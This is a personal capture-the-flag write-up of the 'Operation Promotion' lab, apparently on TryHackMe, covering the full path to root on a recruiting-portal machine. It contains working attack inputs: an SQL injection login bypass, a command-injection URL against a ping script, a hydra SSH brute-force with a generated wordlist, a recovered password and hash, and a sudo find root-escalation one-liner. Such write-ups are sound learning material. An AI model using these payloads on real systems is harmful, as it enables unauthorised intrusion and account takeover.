Operation_Promotion.md



10.113.135.218 promotion


`sudo nmap -sS -p- promotion`

| PORT    | STATE | SERVICE
|---------|-------|--------
| 22/tcp  | open  | ssh
| 80/tcp  | open  | http
| 139/tcp | open  | netbios-ssn
| 445/tcp | open  | microsoft-ds


`nmap -sC -sV -p22,80,139,445 promotion`

I split the output a bit

| PORT    | STATE | SERVICE | VERSION
|---------|-------|----------|-------
| 22/tcp  | open  | ssh         | OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| 80/tcp  | open  | http        | Apache httpd 2.4.58 ((Ubuntu))
| 139/tcp | open  | netbios-ssn | Samba smbd 4
| 445/tcp | open  | netbios-ssn | Samba smbd 4

```
80/tcp http:
http-robots.txt: 1 disallowed entry 
/admin/
_http-server-header: Apache/2.4.58 (Ubuntu)
_http-title: RecruitCorp - Careers Portal

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
|_clock-skew: -1s
| smb2-time: 
|   date: 2026-11-28T19:29:29
|_  start_date: N/A
|_nbstat: NetBIOS name: RECRUITCORP, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)

Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

so first things first, we will look at the http server /admin  
then probably samba (SMB) - try to enumerate it  
afterwards hopefully we will know an ssh username or have some creds... we will see

so /admin - firstly, SQLi

payloads
 - admin' OR 1='1--
 - it worked!
 
so we have admin dashboard and can lookup user by ID (we are admin, ID 1)

I clicked through a few IDs and got some info to check out later
 - ID 7 - sysmaint: Service account for /admin/sysmaint-checks/ping.php. Do not disable.
 
 
`dirsearch -u http://promotion` - basically nothing  

`gobuster dir -u http://promotion/admin -H "Cookie: PHPSESSID=v7jouflt47htcqapjj8k1d3tk9" -w /usr/share/wordlists/dirb/common.txt -x js,php` - nothing as well


so now we move on to samba

`smbmap -H promotion`  
```
public READ ONLY
IPC$   NO ACCESS
```

`smbclient //promotion/public -N`

there was just a readme:
```
This share is reserved for future internal file distribution.
Nothing to see here yet.
- IT
```

I also tried some injection into the /admin user search and ran nikto on /admin  

`nikto -h http://promotion/admin/ -Add-header "Cookie: PHPSESSID=v7jouflt47htcqapjj8k1d3tk9"` - found only what I found

Well now I have no more ideas so let's try the service versions if they're vulnerable and if not we will think more


port 80: Apache HTTP Server 2.4.58

[cybersecurity-help](https://www.cybersecurity-help.cz/vdb/soft/apache_foundation/apache_http_server/2.4.58/)

there is a lot of stuff wrong:
 - race condition (we're going to try this)
 - 50 different overflows (I am not able to do this safely)
 - SSRF with chinese PoCs (saved for later)

[race condition](https://www.cybersecurity-help.cz/vdb/vulns/165851/)  

an auxiliary msf moldule for this but finding a full public exploit which is a bit more verified than 10 stars on github seemed almost impossible.

Reading through my findings, I remembered the sysmaint ping thing

`http://promotion/admin/sysmaint-checks/ping.php`

of course it is extremely vulnerable... why do I even bother with real-world CVEs

`http://promotion/admin/sysmaint-checks/ping.php?host=google.com;ls%20-la`

```
PING google.com (142.251.110.139) 56(84) bytes of data.

--- google.com ping statistics ---
1 packets transmitted, 0 received, 100% packet loss, time 0ms

total 12
drwxr-xr-x 2 www-data www-data 4096 May  9  2026 .
drwxr-xr-x 4 www-data www-data 4096 May  9  2026 ..
-rwxr-xr-x 1 www-data www-data  404 May  9  2026 ping.php
```

so we have command execution and can get a rev (much better path than chinese exploits)

I first tried bash -i (did not work), so let's try nc - nc mkfifo

[https://www.revshells.com/] - nc mkfifo, URL encoded (if I put it here I would likely get flagged)

we are **www-data**

we can now see configuration of the user search - sqlite3, with probably zero sanitization

```sql
$db = new SQLite3('/var/lib/recruitcorp/app.db');
$stmt = $db->prepare("SELECT id, username, role, notes FROM users WHERE id=:id");
```
saved for later

we also found:
 - /home/jford
 - configurations for all the services we found along the way

I brought over LinEnum.sh to speed it up

```
[-] Kernel information:
Linux recruitcorp 6.17.0-1015-aws #15~24.04.1-Ubuntu SMP Thu May  7 17:00:14 UTC 2026 x86_64 x86_64 x86_64 GNU/Linux


[-] Kernel information (continued):
Linux version 6.17.0-1015-aws (buildd@lcy02-amd64-003) (x86_64-linux-gnu-gcc-13 (Ubuntu 13.3.0-6ubuntu2~24.04.1) 13.3.0, GNU ld (GNU Binutils for Ubuntu) 2.42) #15~24.04.1-Ubuntu SMP Thu May  7 17:00:14 UTC 2026

VERSION="24.04.4 LTS (Noble Numbat)"

[-] Sudo version:
Sudo version 1.9.15p5


[-] Apache version:
Server version: Apache/2.4.58 (Ubuntu)
Server built:   2026-05-05T13:22:45
```

`find / -perm /4000 2>/dev/null` - nothing stands out

so we have sudo version, kernel version, apache version and will explore them in this order

I found no direct exploit for any of these

I manually found a hash for jford: $2b$10$QzkXmGndA2cQLozO3xAN6eWKrl6ZXyzhYTJNF67exOmTmN5oVSEfq (bcrypt) but the estimated solve time was not very promising (ETA: 2030-06-23 18:57) so I dropped it.


welp, I have no ideas. [[ insert multiple other reasons for cheating ]]

### [Oxb0b - the GOAT](https://0xb0b.gitbook.io/writeups/tryhackme/2026/operation-promotion)

**all of the subsequent commands and solutions until the next heading were stolen from the writeup**

the solutions is incredibly weird.

We were supposed to infer that as the main page says something about Spring 2026,  
the specific user we have access to would have a password that is a permutation of Spring2026.

So we make a wordlist based on spring2026 with hashcat to run a bruteforce attack against SSH user jford

note: due to me having Kali in a VM I am basically unable to use hashcat, so just imagine I ran these commands

```
echo "spring2026" > base.txt

hashcat --stdout base.txt -r /usr/share/hashcat/rules/dive.rule > wordlist.txt

hydra -l jford -P wordlist.txt promotion ssh   
```
login: jford   password: spring2026!

### back to my work

note: to generate passwords, I could have used [cupp.py](https://github.com/mebus/cupp), but decided not to bother

`ssh jford@promotion` and put the pass

`sudo -l`

```
Matching Defaults entries for jford on recruitcorp:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty

User jford may run the following commands on recruitcorp:
    (root) NOPASSWD: /usr/bin/find
```

ok, [gtfobins](https://gtfobins.org/gtfobins/find/)

`sudo find . -exec /bin/sh -p \; -quit`

`id`  
uid=0(root) gid=0(root) groups=0(root)


--end--
